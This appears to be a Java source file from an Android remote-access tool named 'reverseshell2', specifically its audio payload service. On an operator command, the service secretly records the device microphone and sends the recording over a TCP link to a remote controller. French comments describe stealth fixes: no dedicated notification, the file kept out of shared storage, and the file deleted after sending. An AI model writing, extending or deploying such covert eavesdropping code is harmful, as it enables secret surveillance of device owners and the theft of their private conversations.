package com.example.reverseshell2.Payloads;

import android.app.Service;
import android.content.Intent;
import android.media.MediaRecorder;
import android.os.IBinder;
import android.util.Base64;
import android.util.Log;

import androidx.annotation.Nullable;

import com.example.reverseshell2.TcpClient;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/**
 * Enregistrement audio en arriere-plan, compatible protocole multi-client.
 * [FIX] l'ancienne version ecrivait sur tcpConnection.out (null en mode
 * multi-client) et ne demarrait jamais sur Android < 8. Les messages et le
 * fichier audio (base64) sont maintenant renvoyes par frames via TcpClient.
 *
 * [FIX] discretion : service de fond interne SANS foreground/notification
 * dediee (mainService est deja le service de premier plan de l'app). Le
 * fichier temporaire reste dans le cache prive de l'app (invisible de la
 * galerie / stockage partage) et est supprime des l'arret.
 */
public class audioManager extends Service {

    static String TAG = "audioManagerClass";

    static File audiofile = null;
    MediaRecorder mRecorder = null;
    private final Object recLock = new Object();
    private boolean recording = false;

    private static final ExecutorService WORKER =
            Executors.newSingleThreadExecutor(r -> {
                Thread t = new Thread(r, "audio-worker");
                t.setDaemon(true);
                return t;
            });

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        String ins = intent == null ? null : intent.getStringExtra("ins");

        if ("startFore".equals(ins)) {
            WORKER.submit(new Runnable() {
                @Override
                public void run() {
                    startRecording();
                }
            });
        } else if ("stopFore".equals(ins)) {
            WORKER.submit(new Runnable() {
                @Override
                public void run() {
                    stopRecording();
                }
            });
        } else {
            stopSelf();
        }
        return START_NOT_STICKY;
    }

    private void startRecording() {
        synchronized (recLock) {
            if (recording && mRecorder != null) {
                TcpClient.sendFromService("audio", "Enregistrement audio deja en cours.\n");
                return;
            }
            try {
                File outputDir = getApplicationContext().getCacheDir();
                audiofile = File.createTempFile("sound", ".m4a", outputDir);
            } catch (IOException e) {
                Log.e(TAG, "cache access error", e);
                TcpClient.sendFromService("audio", "Erreur audio : stockage cache inaccessible (" + e.getMessage() + ").\n");
                stopSelf();
                return;
            }

            MediaRecorder rec = null;
            try {
                rec = new MediaRecorder();
                rec.setAudioSource(MediaRecorder.AudioSource.MIC);
                rec.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
                rec.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
                rec.setOutputFile(audiofile.getAbsolutePath());
                rec.prepare();
                rec.start();
                mRecorder = rec;
                recording = true;
                TcpClient.sendFromService("audio", "Enregistrement audio demarre.\n");
            } catch (Throwable e) {
                Log.e(TAG, "startRecording error", e);
                if (rec != null) {
                    try {
                        rec.release();
                    } catch (Exception ignored) {
                    }
                }
                mRecorder = null;
                recording = false;
                if (audiofile != null) {
                    audiofile.delete();
                    audiofile = null;
                }
                TcpClient.sendFromService("audio", "Erreur demarrage audio : " + e.getMessage() + "\n");
                stopSelf();
            }
        }
    }

    private void stopRecording() {
        synchronized (recLock) {
            if (mRecorder == null) {
                TcpClient.sendFromService("audio", "Aucun enregistrement audio en cours.\n");
                stopSelf();
                return;
            }
            MediaRecorder rec = mRecorder;
            mRecorder = null;
            recording = false;
            boolean stopped = true;
            try {
                rec.stop();
            } catch (Throwable e) {
                stopped = false;
                Log.e(TAG, "MediaRecorder.stop error", e);
            }
            try {
                rec.reset();
            } catch (Throwable ignored) {
            }
            try {
                rec.release();
            } catch (Throwable ignored) {
            }

            File file = audiofile;
            audiofile = null;
            if (stopped && file != null && file.exists() && file.length() > 0) {
                try {
                    // [FIX] envoi en morceaux : plus aucune limite de taille audio.
                    long size = file.length();
                    TcpClient.sendFromService("audio",
                            "Envoi de l'audio (" + size + " octets)...\n");
                    boolean sent = TcpClient.sendFileFromService("Audio", ".m4a", file);
                    if (sent) {
                        TcpClient.sendFromService("audio",
                                "Audio envoye (" + size + " octets).\n");
                    } else {
                        TcpClient.sendFromService("audio",
                                "Echec envoi audio (" + size + " octets).\n");
                    }
                } catch (Throwable e) {
                    Log.e(TAG, "read audio error", e);
                    TcpClient.sendFromService("audio", "Erreur lecture audio : " + e.getMessage() + "\n");
                }
            } else {
                TcpClient.sendFromService("audio", "Enregistrement audio vide ou echec.\n");
            }
            if (file != null) {
                file.delete();
            }
            stopSelf();
        }
    }

    private static byte[] readFile(File file) throws IOException {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        try (FileInputStream in = new FileInputStream(file)) {
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) > 0) {
                bos.write(buf, 0, n);
            }
        }
        return bos.toByteArray();
    }

    @Override
    public void onDestroy() {
        synchronized (recLock) {
            if (mRecorder != null) {
                try {
                    mRecorder.stop();
                } catch (Throwable ignored) {
                }
                try {
                    mRecorder.release();
                } catch (Throwable ignored) {
                }
                mRecorder = null;
            }
            recording = false;
            if (audiofile != null) {
                audiofile.delete();
                audiofile = null;
            }
        }
        super.onDestroy();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
